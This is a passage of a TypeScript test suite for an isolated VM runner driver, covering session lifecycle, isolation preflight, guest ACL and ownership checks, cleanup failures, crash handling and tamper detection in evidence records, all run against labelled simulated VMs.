    await appendFile(vm.imageFiles[0]!.path, "changed image\n");
    const changedImage = await failures({});
    assert.deepEqual(failed(changedImage), ["vm-image-identity"]);
    assert.match(changedImage.checks.find((check) => check.name === "vm-image-identity")!.detail, /does not match its pinned SHA-256/);
  });
});

function preflightRequest(): Record<string, unknown> {
  return { nonce: nonce(), hostWitness: { address: "127.0.0.1", port: 9 }, canaryPath: "/private/tmp/nightwatch-no-such-canary", protectedPaths: [], externalTargets: [] };
}

async function waitForFile(path: string): Promise<void> {
  for (let waited = 0; !(await access(path).then(() => true, () => false)); waited += 50) {
    assert.ok(waited < 15_000, `${path} never appeared`);
    await new Promise((wake) => setTimeout(wake, 50));
  }
}

test("[simulated VM] lifecycle: created, preflighted, executing, completed, each recorded; then destroyed with nothing left and nothing secret in arguments", async () => {
  await withFakeVm({}, async (vm, root) => {
    const fixture = await candidateFixture(root, { "test:coding": "leak" });
    const session = await openSession(vm);
    const phases = async () => (await readState(vm, session.sessionId)).transitions.map((entry) => entry.phase);
    assert.deepEqual(await phases(), ["created", "preflighted"], "open probes the session's own VM before answering");
    assert.equal((await readState(vm, session.sessionId)).answered, true);
    assert.deepEqual(await sessionFiles(vm), [`${session.sessionId}.json`], "no lock is held between operations");
    refused(await callDriver(vm, "finish", { sessionId: session.sessionId }), /cannot finish in state preflighted/, "finish before receive");

    const received = await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: await stageBundle(fixture, session.nonce) });
    assert.equal(received.code, 0, received.stderr);
    assert.deepEqual(await phases(), ["created", "preflighted", "executing"]);
    refused(await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: await stageBundle(fixture, session.nonce) }), /cannot receive in state executing/, "one transfer per session");
    for (const script of FIVE) {
      const ran = await callDriver(vm, "run", { sessionId: session.sessionId, script, timeoutMs: 60_000 });
      assert.equal(ran.code, 0, `${script}: ${ran.stderr}`);
      assert.equal(ran.json!.cleanup, "clean", `${script}: its processes were confirmed gone`);
    }
    assert.equal((await readFile(join(vm.stateDirectory, "sessions", `${session.sessionId}.json`), "utf8")).includes(LEAKED_TOKEN), false, "session state holds no suite output");

    const finished = await callDriver(vm, "finish", { sessionId: session.sessionId });
    assert.equal(finished.code, 0, finished.stderr);
    assert.deepEqual([finished.json!.completed, finished.json!.phase], [true, "completed"]);
    assert.ok((finished.json!.suites as { cleanup: string }[]).every((suite) => suite.cleanup === "clean"));
    assert.equal(JSON.stringify(finished.json).includes(LEAKED_TOKEN), false, "evidence holds hashes, not output");
    assert.deepEqual(await phases(), ["created", "preflighted", "executing", "completed"]);
    refused(await callDriver(vm, "run", { sessionId: session.sessionId, script: "typecheck", timeoutMs: 60_000 }), /cannot run in state completed/, "nothing runs after completion");

    const destroyed = await callDriver(vm, "destroy", { sessionId: session.sessionId });
    assert.equal(destroyed.code, 0, destroyed.stderr);
    assert.deepEqual(destroyed.json, { destroyed: true, sessionId: session.sessionId, phase: "completed" });
    assert.deepEqual(await sessionFiles(vm), [], "no session state or lock is left");
    refused(await callDriver(vm, "destroy", { sessionId: session.sessionId }), /unknown session/, "destroyed once");

    const calls = await vm.calls();
    const agentCalls = calls.filter((call) => call.command === "exec" && call.args.includes("--input-type=module"));
    assert.ok(agentCalls.length >= FIVE.length + 3, "prepare, probe, verify, and every suite went through the agent");
    for (const call of agentCalls) {
      assert.deepEqual(call.args.slice(2), ["/usr/bin/env", "-i", "PATH=/usr/local/bin:/usr/bin:/bin:/usr/sbin:/sbin", "LANG=C", "LC_ALL=C", "/usr/local/bin/node", "--input-type=module", "-"], "the agent's arguments are fixed");
    }
    for (const arg of calls.flatMap((call) => call.args)) {
      assert.equal(arg.includes(session.nonce), false, "the session nonce never appears in a command line");
      assert.equal(arg.includes(LEAKED_TOKEN), false);
      assert.doesNotMatch(arg, /^[A-Za-z0-9+/=]{60,}$/, "no encoded request in a command line");
    }
  });
});

test("[simulated VM] open is blocked when the session's own VM fails isolation, and its VM and state are removed", async () => {
  await withFakeVm({}, async (vm) => {
    const cases: [string, FakeVmSettings, RegExp][] = [
      ["network escape", { guest: { network: "open" } }, /failed its own isolation preflight: the guest reached external hosts/],
      ["host files visible", { guest: { hostFiles: "exposed" } }, /host paths are visible in the guest/],
      ["no nested Seatbelt", { guest: { nestedSeatbelt: false } }, /nested Seatbelt is unavailable/],
      ["VM does not boot", { bootFails: true }, /stopped while booting/],
    ];
    for (const [label, settings, pattern] of cases) {
      await vm.configure(settings);
      const fresh = nonce();
      blocked(await callDriver(vm, "open", { nonce: fresh, runnerId: DRIVER_ID }), pattern, label);
      assert.deepEqual(await vm.vms(), [], `${label}: the VM was left behind`);
      assert.deepEqual(await sessionFiles(vm), [], `${label}: session state was left behind`);
      await vm.configure({});
      refused(await callDriver(vm, "open", { nonce: fresh, runnerId: DRIVER_ID }), /nonce was already used/, `${label}: the nonce is spent`);
    }
  });
});

test("[simulated VM] the guest's private tree and programs: an unsafe guest root, or a program or PATH directory a non-root user could rewrite, blocks open and preflight before any candidate code runs", async () => {
  await withFakeVm({}, async (vm, root) => {
    const config = fakeVmRunnerConfig(vm);
    const cases: [string, FakeGuestSettings, RegExp][] = [
      ["missing root", { rootState: "missing" }, /guest\/nightwatch does not exist/],
      ["world-writable root", { rootState: "shared" }, /guest\/nightwatch could be replaced by another user \(owner \d+, mode 777\)/],
      ["root replaced by a link", { rootState: "symlink" }, /guest\/nightwatch is a symbolic link/],
      ["root already holds files", { rootState: "dirty" }, /guest\/nightwatch is not empty, so this VM is not a fresh clone/],
      ["root under a writable, non-sticky parent", { rootState: "writable-parent" }, /\/guest could be replaced by another user \(owner \d+, mode 777\)/],
      ["root opened up by an ACL despite mode 0700", { rootState: "acl-root" }, /guest\/nightwatch has an ACL that lets others change it \(0: group:everyone allow add_file,add_subdirectory,delete_child\)/],
      ["parent opened up by an ACL despite mode 0755", { rootState: "acl-parent" }, /\/guest has an ACL that lets others change it/],
      ["npm someone else can rewrite", { untrusted: "tool" }, /planted\/npm could be replaced by another user/],
      ["a PATH directory anyone can write", { untrusted: "path" }, /planted could be replaced by another user \(owner \d+, mode 777\)/],
    ];
    for (const [label, guest, pattern] of cases) {
      await vm.configure({ guest });
      blocked(await callDriver(vm, "open", { nonce: nonce(), runnerId: DRIVER_ID }), pattern, label);
      assert.deepEqual(await vm.vms(), [], `${label}: the VM was left behind`);
      const preflight = await preflightRunner(commandRunnerDriver(config), config, false);
      assert.notEqual(preflight.status, "passed", `${label}: preflight passed`);
      assert.match(JSON.stringify(preflight), pattern, `${label}: preflight names the problem`);
    }

    await vm.configure({ guest: { rootState: "acl-deny" } });
    const restricted = await openSession(vm);
    assert.equal((await callDriver(vm, "destroy", { sessionId: restricted.sessionId })).code, 0, "ACL entries that only deny rights are accepted");

    await vm.configure({});
    const fixture = await candidateFixture(root, { "test:coding": "pass" });
    const session = await openSession(vm);
    const [name] = await vm.vms();
    await chmod(join(vm.root, "vms", name!, "guest", "nightwatch"), 0o777);
    const received = await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: await stageBundle(fixture, session.nonce) });
    assert.notEqual(received.code, 0, "a guest root opened up after prepare is not trusted again");
    assert.match(received.stderr, /guest\/nightwatch could be replaced by another user/);
    await callDriver(vm, "destroy", { sessionId: session.sessionId });
  });
});

test("[unit] the driver's and the UTM guest agent's ACL checks read `ls -lde` strictly and fail closed on anything unexpected", async () => {
  const header = "drwxr-xr-x+ 3 root  wheel  96 Dec 22 12:00 /x";
  const cases: [string, string, number, "ok" | "granted" | "unreadable"][] = [
    ["no ACL", "drwxr-xr-x  43 root  wheel  1376 Dec 17 10:14 /x\n", 0, "ok"],
    ["deny entries only", `${header}\n 0: group:everyone deny delete,chown\n`, 0, "ok"],
    ["allow without write rights", `${header}\n 0: group:everyone allow list,search,readattr\n`, 0, "ok"],
    ["allow add_file", `${header}\n 0: group:everyone allow list,add_file\n`, 0, "granted"],
    ["inherited allow write", `${header}\n 0: user:someone inherited allow write,append,file_inherit\n`, 0, "granted"],
    ["second entry allows delete_child", `${header}\n 0: group:everyone deny chown\n 1: group:staff allow delete_child\n`, 0, "granted"],
    ["principal with spaces and the word allow", `${header}\n 0: group:a allow b allow write\n`, 0, "granted"],
    ["ACL shown as @ (extended attributes too)", "drwxr-xr-x@ 3 root  wheel  96 Dec 22 12:00 /x\n 0: group:everyone allow writeattr\n", 0, "granted"],
    ["+ but no entries (truncated)", `${header}\n`, 0, "unreadable"],
    ["entries missing in the middle", `${header}\n 0: group:everyone deny chown\n 2: group:staff allow write\n`, 0, "unreadable"],
    ["entry without an index colon", `${header}\n 0 group:everyone allow write\n`, 0, "unreadable"],
    ["entry with unknown decision", `${header}\n 0: group:everyone grant write\n`, 0, "unreadable"],
    ["a name that spans lines", "drwxr-xr-x  3 root  wheel  96 Dec 22 12:00 /x\ny\n", 0, "unreadable"],
    ["empty output", "", 0, "unreadable"],
    ["not a mode line", "ls: /x: No such file or directory\n", 0, "unreadable"],
    ["ls failed", "", 1, "unreadable"],
  ];
  const bodies: string[] = [];
  for (const file of [DRIVER_PATH, join(DRIVER_PATH, "..", "nightwatch-utm-guest-agent.mjs")]) {
    const source = await readFile(file, "utf8");
    const start = source.indexOf("function aclProblems(target) {");
    assert.ok(start > 0, `${file} has aclProblems`);
    const body = source.slice(start, source.indexOf("\n}\n", start) + 2);
    bodies.push(body.replace(/env: [^,]+, timeout/, "env, timeout"));
    for (const [label, stdout, status, expected] of cases) {
      const calls: string[][] = [];
      const check = new Function("cp", "BASE_ENV", `${body}\nreturn aclProblems;`)(
        { spawnSync: (file: string, args: string[]) => (calls.push([file, ...args]), { status, stdout }) },
        { LC_ALL: "C" },
      ) as (target: string) => string[];
      const problems = check("/x");
      assert.deepEqual(calls, [["/bin/ls", "-lde", "/x"]], `${label}: runs /bin/ls by absolute path`);
      const got = problems.length === 0 ? "ok" : /could not be read/.test(problems[0]!) ? "unreadable" : /lets others change it/.test(problems[0]!) ? "granted" : "other";
      assert.equal(got, expected, `${file}: ${label}: ${JSON.stringify(problems)}`);
    }
  }
  assert.equal(bodies[0], bodies[1], "the driver and the guest agent enforce the same ACL policy");
});

test("[simulated VM] cleanup failures are never silent: they fail the session, exit 1, reach the host as a crash, and stop new VMs until resolved", async () => {
  await withFakeVm({}, async (vm, root) => {
    const fixture = await candidateFixture(root);

    const one = await openSession(vm);
    await vm.configure({ deleteFails: true });
    failedExit(await callDriver(vm, "destroy", { sessionId: one.sessionId }), /could not clean up VM .*delete failed \(simulated\)/, "delete fails");
    const stuck = await readState(vm, one.sessionId);
    assert.equal(stuck.phase, "failed");
    assert.match(stuck.cleanupError ?? "", /delete failed/);
    await vm.configure({ deleteLies: true });
    failedExit(await callDriver(vm, "destroy", { sessionId: one.sessionId }), /still answers after delete/, "delete claims success but the VM remains");
    await vm.configure({});
    assert.equal((await callDriver(vm, "destroy", { sessionId: one.sessionId })).code, 0);

    await vm.configure({ guest: { network: "open" }, deleteFails: true });
    failedExit(await callDriver(vm, "open", { nonce: nonce(), runnerId: DRIVER_ID }), /failed its own isolation preflight.*could not be cleaned up/, "a blocked open whose VM cannot be removed");
    const abandoned = (await sessionFiles(vm))[0]!.replace(/\.json$/, "");
    assert.equal((await readState(vm, abandoned)).phase, "failed");
    await vm.configure({ deleteFails: true });
    failedExit(await callDriver(vm, "open", { nonce: nonce(), runnerId: DRIVER_ID }), /earlier abandoned VMs could not be cleaned up, so no new VM is started/, "no new VM while one is abandoned");
    failedExit(await callDriver(vm, "preflight", preflightRequest()), /earlier abandoned VMs/, "no preflight VM either");
    await vm.configure({});
    const two = await openSession(vm);
    assert.deepEqual(await vm.vms(), [two.sessionId], "the abandoned VM was swept before a new one started");
    assert.deepEqual(await sessionFiles(vm), [`${two.sessionId}.json`]);

    await vm.configure({ tamper: "workspace", deleteFails: true });
    failedExit(await callDriver(vm, "receive", { sessionId: two.sessionId, bundle: await stageBundle(fixture, two.nonce) }), /transfer verification failed.*could not be cleaned up/, "a refused transfer whose VM is stuck");
    assert.equal((await readState(vm, two.sessionId)).phase, "failed");
    await vm.configure({});
    failedExit(await callDriver(vm, "run", { sessionId: two.sessionId, script: "typecheck", timeoutMs: 60_000 }), /cannot run in state failed/, "a failed session runs nothing");
    assert.equal((await callDriver(vm, "destroy", { sessionId: two.sessionId })).code, 0);

    const three = await openSession(vm);
    const received = await callDriver(vm, "receive", { sessionId: three.sessionId, bundle: await stageBundle(fixture, three.nonce) });
    assert.equal(received.code, 0, received.stderr);
    await vm.configure({ guest: { survivors: true } });
    failedExit(await callDriver(vm, "run", { sessionId: three.sessionId, script: "typecheck", timeoutMs: 60_000 }), /typecheck left processes in the session VM that could not be stopped/, "suite survivors");
    const survivorState = await readState(vm, three.sessionId);
    assert.deepEqual([survivorState.phase, survivorState.vmDestroyed], ["failed", true], "the VM is torn down to stop what survived");
    await vm.configure({});
    const evidence = await callDriver(vm, "finish", { sessionId: three.sessionId });
    assert.equal(evidence.code, 0, evidence.stderr);
    assert.deepEqual([evidence.json!.completed, evidence.json!.phase, evidence.json!.suites[0].cleanup], [false, "failed", "failed"]);
    const problems = verifyRunnerEvidence(evidence.json, {
      nonce: three.nonce,
      sessionId: three.sessionId,
      runner: { id: DRIVER_ID, version: DRIVER_VERSION, kind: "vm", imageDigest: vm.imageDigest },
      candidate: fixture.candidate,
      workspaceSha256: received.json!.workspaceSha256 as string,
      dependencyTreeSha256: null,
      observed: [],
      notBefore: new Date(Date.now() - 600_000),
      notAfter: new Date(),
    });
    assert.ok(problems.includes("failed: the runner could not confirm typecheck left no processes behind"), problems.join("; "));
    assert.ok(problems.some((problem) => /runner's session failed/.test(problem)), problems.join("; "));
    assert.equal((await callDriver(vm, "destroy", { sessionId: three.sessionId })).code, 0);

    await vm.configure({ deleteFails: true });
    failedExit(await callDriver(vm, "preflight", preflightRequest()), /could not clean up VM nwvm-pf-/, "a preflight VM that cannot be removed");
    assert.equal((await vm.vms()).filter((name) => name.startsWith("nwvm-pf-")).length, 1);
    await vm.configure({});
    assert.equal((await callDriver(vm, "preflight", preflightRequest())).code, 0);
    assert.deepEqual(await vm.vms(), [], "the next preflight swept the stuck one first");

    const driver = commandRunnerDriver(fakeVmRunnerConfig(vm));
    const hostSession = await driver.open({ nonce: nonce(), runnerId: DRIVER_ID });
    await vm.configure({ deleteFails: true });
    await assert.rejects(hostSession.destroy(), (error: unknown) => error instanceof RunnerCrashedError && error instanceof EnvironmentFailedError && /delete failed/.test(error.message));
    await vm.configure({ guest: { network: "open" } });
    await assert.rejects(driver.open({ nonce: nonce(), runnerId: DRIVER_ID }), (error: unknown) => error instanceof RunnerBlockedError);
    await vm.configure({});
    await hostSession.destroy();
  });
});

test("[simulated VM] one driver process per session: concurrent use is refused, a killed driver fails the session, and a foreign guest refuses to act", async () => {
  await withFakeVm({}, async (vm, root) => {
    const fixture = await candidateFixture(root, { "test:app": "hang", "test:approvals": "hang" });
    const session = await openSession(vm);
    assert.equal((await callDriver(vm, "receive", { sessionId: session.sessionId, bundle: await stageBundle(fixture, session.nonce) })).code, 0);
    const lock = join(vm.stateDirectory, "sessions", `${session.sessionId}.lock`);

    const running = callDriver(vm, "run", { sessionId: session.sessionId, script: "test:app", timeoutMs: 3000 });
    await waitForFile(lock);
    refused(await callDriver(vm, "finish", { sessionId: session.sessionId }), /busy with run in driver process \d+; concurrent use is refused/, "concurrent finish");
    refused(await callDriver(vm, "run", { sessionId: session.sessionId, script: "typecheck", timeoutMs: 60_000 }), /busy with run/, "concurrent run");
    refused(await callDriver(vm, "destroy", { sessionId: session.sessionId }), /busy with run/, "concurrent destroy");
    const timedOut = await running;
    assert.equal(timedOut.code, 0, timedOut.stderr);
    assert.deepEqual([timedOut.json!.timedOut, timedOut.json!.cleanup], [true, "clean"]);
    assert.deepEqual(await sessionFiles(vm), [`${session.sessionId}.json`], "the lock is released");

    const killed = await callDriver(vm, "run", { sessionId: session.sessionId, script: "test:approvals", timeoutMs: 3000 }, { killAfterMs: 1500, killSignal: "SIGKILL" });
    assert.equal(killed.code, null, "the driver was killed outright");
    assert.ok(await access(lock).then(() => true, () => false), "a killed driver leaves its lock behind");
    const afterCrash = await callDriver(vm, "finish", { sessionId: session.sessionId });
    assert.equal(afterCrash.code, 0, afterCrash.stderr);
    assert.deepEqual([afterCrash.json!.completed, afterCrash.json!.phase], [false, "failed"]);
    const crashedState = await readState(vm, session.sessionId);
    assert.equal(crashedState.phase, "failed");
    assert.match(crashedState.transitions.at(-1)!.reason ?? "", /driver process \d+ crashed during run/);
    failedExit(await callDriver(vm, "run", { sessionId: session.sessionId, script: "typecheck", timeoutMs: 60_000 }), /cannot run in state failed/, "a crashed session runs nothing more");
    assert.equal((await callDriver(vm, "destroy", { sessionId: session.sessionId })).code, 0);
    await assertNoSuiteProcesses("after SIGKILL");

    const a = await openSession(vm);
    const b = await openSession(vm);
    for (const opened of [a, b]) assert.equal((await callDriver(vm, "receive", { sessionId: opened.sessionId, bundle: await stageBundle(fixture, opened.nonce) })).code, 0);
    const stateFile = join(vm.stateDirectory, "sessions", `${a.sessionId}.json`);
    await writeFile(stateFile, (await readFile(stateFile, "utf8")).split(a.nonce).join(b.nonce));
    failedExit(await callDriver(vm, "run", { sessionId: a.sessionId, script: "typecheck", timeoutMs: 60_000 }), /this VM belongs to a different session/, "a guest bound to another session");
    assert.equal((await readState(vm, a.sessionId)).phase, "failed");
    const evidenceB = await callDriver(vm, "finish", { sessionId: b.sessionId });
    assert.equal(evidenceB.code, 0, evidenceB.stderr);
    const crossed = verifyRunnerEvidence(evidenceB.json, {
      nonce: a.nonce,
      sessionId: a.sessionId,
      runner: { id: DRIVER_ID, version: DRIVER_VERSION, kind: "vm", imageDigest: vm.imageDigest },
      candidate: fixture.candidate,
      workspaceSha256: "0".repeat(64),
      dependencyTreeSha256: null,
      observed: [],
      notBefore: new Date(Date.now() - 600_000),
      notAfter: new Date(),
    });
    assert.ok(crossed.includes("stale: the evidence is not from this validation session"), "evidence from another session is rejected");
    for (const opened of [a, b]) assert.equal((await callDriver(vm, "destroy", { sessionId: opened.sessionId })).code, 0);
  });
});

test("[simulated VM] the remaining transitions: interrupted open, receive, and preflight clean up; later failures turn interrupted, completed, and unfinished sessions into failed", async () => {
  await withFakeVm({}, async (vm, root) => {
    const fixture = await candidateFixture(root);

    await vm.configure({ bootDelayMs: 4000 });
    const interruptedOpen = await callDriver(vm, "open", { nonce: nonce(), runnerId: DRIVER_ID }, { killAfterMs: 1000 });
    assert.equal(interruptedOpen.code, 130, interruptedOpen.stderr);
    assert.match(interruptedOpen.stderr, /interrupted by SIGTERM; cleaned up/);
    assert.deepEqual(await vm.vms(), [], "created -> interrupted: the booting VM is removed");
    assert.deepEqual(await sessionFiles(vm), [], "an open that never answered leaves no session");
    const interruptedPreflight = await callDriver(vm, "preflight", preflightRequest(), { killAfterMs: 1000 });
    assert.equal(interruptedPreflight.code, 130, interruptedPreflight.stderr);
    assert.deepEqual(await vm.vms(), [], "an interrupted preflight removes its throwaway VM");
    assert.deepEqual(await readdir(join(vm.stateDirectory, "scratch")), []);

    await vm.configure({ crash: { command: "verify", at: 1 } });
    const lostInTransfer = await openSession(vm);
    stopped(await callDriver(vm, "receive", { sessionId: lostInTransfer.sessionId, bundle: await stageBundle(fixture, lostInTransfer.nonce) }), /the guest verify ended/, "preflighted -> interrupted");
    const lostState = await readState(vm, lostInTransfer.sessionId);
    assert.deepEqual([lostState.phase, lostState.vmDestroyed], ["interrupted", true]);
    await vm.configure({});
    refused(await callDriver(vm, "finish", { sessionId: lostInTransfer.sessionId }), /never received a candidate/, "no evidence without a transfer");
    assert.equal((await callDriver(vm, "destroy", { sessionId: lostInTransfer.sessionId })).code, 0);

    const lostRun = await openSession(vm);
    assert.equal((await callDriver(vm, "receive", { sessionId: lostRun.sessionId, bundle: await stageBundle(fixture, lostRun.nonce) })).code, 0);
    await vm.configure({ crash: { command: "run", at: 1 }, deleteFails: true });
    failedExit(await callDriver(vm, "run", { sessionId: lostRun.sessionId, script: "typecheck", timeoutMs: 60_000 }), /could not clean up VM/, "interrupted -> failed when the lost VM cannot be removed");
    assert.deepEqual((await readState(vm, lostRun.sessionId)).transitions.map((entry) => entry.phase), ["created", "preflighted", "executing", "interrupted", "failed"]);
    await vm.configure({});
    assert.equal((await callDriver(vm, "destroy", { sessionId: lostRun.sessionId })).code, 0);

    const unfinished = await openSession(vm);
    assert.equal((await callDriver(vm, "receive", { sessionId: unfinished.sessionId, bundle: await stageBundle(fixture, unfinished.nonce) })).code, 0);
    assert.equal((await callDriver(vm, "run", { sessionId: unfinished.sessionId, script: "typecheck", timeoutMs: 60_000 })).code, 0);
    const partial = await callDriver(vm, "finish", { sessionId: unfinished.sessionId });
    assert.deepEqual([partial.json!.completed, partial.json!.phase], [false, "failed"], "executing -> failed when finished early");
    assert.equal((await callDriver(vm, "destroy", { sessionId: unfinished.sessionId })).code, 0);

    const done = await openSession(vm);
    assert.equal((await callDriver(vm, "receive", { sessionId: done.sessionId, bundle: await stageBundle(fixture, done.nonce) })).code, 0);
    for (const script of FIVE) assert.equal((await callDriver(vm, "run", { sessionId: done.sessionId, script, timeoutMs: 60_000 })).code, 0);
    assert.equal((await callDriver(vm, "finish", { sessionId: done.sessionId })).json!.phase, "completed");
    await vm.configure({ deleteFails: true });
    failedExit(await callDriver(vm, "destroy", { sessionId: done.sessionId }), /delete failed/, "completed -> failed when cleanup fails");
    assert.deepEqual((await readState(vm, done.sessionId)).transitions.map((entry) => entry.phase), ["created", "preflighted", "executing", "completed", "failed"]);
    await vm.configure({});
    assert.equal((await callDriver(vm, "destroy", { sessionId: done.sessionId })).code, 0);
  });
});

test("[unit] evidence binding: a trusted record must carry its pins, session, and passed independent checks; tampering is detected", async () => {
  const candidate = { revision: "1".repeat(40), tree: "2".repeat(40), baseRevision: "3".repeat(40), patchSha256: "4".repeat(64) };
  const checks = [
    ...TRUSTED_INDEPENDENT_CHECKS.map((name) => ({ name, ok: true, detail: "", basis: "independent" })),
    { name: "nested-seatbelt", ok: true, detail: "", basis: "driver-attested" },
  ];
  const base = {
    schema: ISOLATED_EVIDENCE_SCHEMA,
    runner: { id: DRIVER_ID, version: DRIVER_VERSION, kind: "vm", imageDigest: `sha256:${"5".repeat(64)}` },
    trusted: true,
    simulated: false,
    candidate,
    dependencies: { lockfileSha256: null, treeSha256: null },
    driver: { command: DRIVER_PATH, sha256: "6".repeat(64), basis: "independent" },
    vm: { image: "base", toolSha256: "7".repeat(64), imageDigest: `sha256:${"5".repeat(64)}`, basis: "independent" },
    session: { nonce: "8".repeat(32), sessionId: `nwvm-${"9".repeat(32)}`, unique: true, basis: "independent" },
    preflight: { status: "passed", checks },
    isolation: { independent: TRUSTED_INDEPENDENT_CHECKS, driverAttested: ["nested-seatbelt"], failed: [] },
    transfer: { workspaceSha256: "a".repeat(64), configSha256: "b".repeat(64), files: 3, runnerMatch: "driver-attested" },
    commands: FIVE.map((script) => ({ script, status: "passed", exitCode: 0, timedOut: false, durationMs: 1, outputSha256: "c".repeat(64), summary: "", reason: null })),
    runnerEvidenceSha256: "d".repeat(64),
    verified: true,
    problems: [],
    startedAt: new Date().toISOString(),
    completedAt: new Date().toISOString(),
  };
  assert.deepEqual(verifyIsolatedValidationEvidence(sealEvidence(base), FIVE), []);
  const problems = (changes: Record<string, unknown>) => verifyIsolatedValidationEvidence(sealEvidence({ ...base, ...changes }), FIVE);
  assert.ok(problems({ preflight: { status: "passed", checks: checks.filter((check) => check.name !== "vm-image-identity") } }).some((problem) => /lacks passed independent checks: vm-image-identity/.test(problem)));
  assert.ok(problems({ preflight: { status: "passed", checks: checks.map((check) => (check.name === "host-witness" ? { ...check, basis: "driver-attested" } : check)) } }).some((problem) => /host-witness/.test(problem)), "a driver's claim cannot stand in for an independent check");
  assert.ok(problems({ session: { ...base.session, unique: false } }).some((problem) => /never seen before/.test(problem)));
  assert.ok(problems({ vm: null }).some((problem) => /pinned driver and VM/.test(problem)));
  assert.ok(problems({ session: {} }).some((problem) => /does not name its session/.test(problem)));
  assert.ok(problems({ driver: {} }).some((problem) => /does not name its driver/.test(problem)));
  assert.ok(problems({ commands: [...base.commands, base.commands[0]] }).some((problem) => problem.startsWith("duplicated")));
  assert.ok(problems({ commands: base.commands.slice(1) }).some((problem) => /no result for typecheck/.test(problem)));
  const sealed = sealEvidence(base) as Record<string, unknown>;
  assert.ok(verifyIsolatedValidationEvidence({ ...sealed, trusted: false }, FIVE).some((problem) => problem.startsWith("tampered")));
});

test("[real discovery] a vm runner configuration must pin its VM tool and image files, and the pins must still match", async () => {
  const vm = await createFakeVm();
  try {
    const config = fakeVmRunnerConfig(vm);
    const write = async (name: string, body: Record<string, unknown>) => {
      const path = join(vm.root, name);
      await writeFile(path, `${JSON.stringify(body)}\n`, { mode: 0o600 });
      return discoverTrustedRunner(path);
    };
    const reason = (result: Awaited<ReturnType<typeof write>>) => ("unavailable" in result ? result.unavailable : "accepted");
    const { vm: _vm, ...withoutVm } = config;
    assert.match(reason(await write("no-vm.json", { ...withoutVm })), /needs a vm block/);
    assert.match(reason(await write("digest.json", { ...config, imageDigest: `sha256:${"0".repeat(64)}` })), /imageDigest must be the digest of vm.imageFiles/);
    assert.match(reason(await write("vm-extra.json", { ...config, vm: { ...config.vm, shares: ["/Users"] } })), /unknown vm fields: shares/);
    assert.match(reason(await write("tool-hash.json", { ...config, vm: { ...config.vm, toolSha256: "f".repeat(64) } })), /VM tool .* pinned SHA-256/);
    const files = [{ path: vm.imageFiles[0]!.path, sha256: "f".repeat(64) }];
    assert.match(reason(await write("image-hash.json", { ...config, imageDigest: vmImageDigest(files), vm: { ...config.vm, imageFiles: files } })), /VM image file .* pinned SHA-256/);
    assert.match(reason(await write("schema.json", { ...config, schema: `${RUNNER_CONFIG_SCHEMA}x` })), /schema must be/);
  } finally {
    await vm.cleanup();
  }
});

test("the fake VM tool and its preload are labelled test doubles", async () => {
  const support = await readFile(new URL("./isolated-runner-driver.test-support.ts", import.meta.url), "utf8");
  assert.equal(support.match(/TEST DOUBLE ONLY/g)?.length, 3);
  const vm = await createFakeVm();
  try {
    assert.match(await readFile(vm.tool, "utf8"), /TEST DOUBLE ONLY/);
    assert.match(await readFile(join(vm.root, "preload.cjs"), "utf8"), /TEST DOUBLE ONLY/);
  } finally {
    await vm.cleanup();
  }
});
